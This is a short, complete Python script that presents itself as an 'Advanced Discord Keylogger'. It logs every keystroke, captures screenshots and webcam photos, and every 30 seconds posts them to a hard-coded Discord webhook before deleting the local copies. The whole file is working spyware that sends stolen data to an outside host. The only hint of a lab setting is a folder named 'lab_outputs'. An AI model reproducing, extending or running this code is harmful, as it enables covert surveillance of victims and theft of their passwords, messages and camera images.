from pynput import keyboard
import pyautogui
import cv2
import requests
import os
import time
import shutil

# Housekeeping
WEBHOOK_URL = "https://discord.com/api/webhooks/1440614552109711360/PYRcMrdFaYt01NW_A6bNTUud6FVTtAHmp14F2OPzacRComgyTShYzLm1CYtP35GkVDGY"
save_dir = "lab_outputs"
os.makedirs(save_dir, exist_ok=True)
KEYLOG_FILE = os.path.join(save_dir, "keylog.txt")

# Main Keystroke Logger Function
def on_press(key):
    try:
        k = key.char
    except:
        k = str(key)
    with open(KEYLOG_FILE, "a") as f:
        f.write(k)

listener = keyboard.Listener(on_press=on_press)
listener.start()

# Screenshot Function
def take_screenshot():
    filename = os.path.join(save_dir, "screenshot.png")
    pyautogui.screenshot().save(filename)
    return filename

# Webcam Capture Function
def take_camera_photo():
    filename = os.path.join(save_dir, "camera.png")
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    if ret:
        cv2.imwrite(filename, frame)
    cap.release()
    return filename

# Send Media and Keystrokes to Discord Webhook
def send_to_discord():
    # Read Keylogs
    keylog_data = ""
    if os.path.exists(KEYLOG_FILE):
        with open(KEYLOG_FILE, "r") as f:
            keylog_data = f.read()
        open(KEYLOG_FILE, "w").close()
    
    # Capture Media
    screenshot = take_screenshot()
    camera = take_camera_photo()
    media_files = [screenshot, camera]

    # Send Keylogs
    requests.post(WEBHOOK_URL, data={"content": f"# Keylogs:\n```{keylog_data}```"})

    # Send Images
    for f in media_files:
        with open(f, "rb") as file_obj:
            requests.post(WEBHOOK_URL, files={"file": file_obj})

    # Cleanup
    for f in os.listdir(save_dir):
        file_path = os.path.join(save_dir, f)
        try:
            if os.path.isfile(file_path):
                os.remove(file_path)
        except Exception as e:
            print(f"Error deleting file {file_path}: {e}")

print("[*] Advanced Discord Keylogger is running successfully...")

while True:
    time.sleep(30)
    send_to_discord()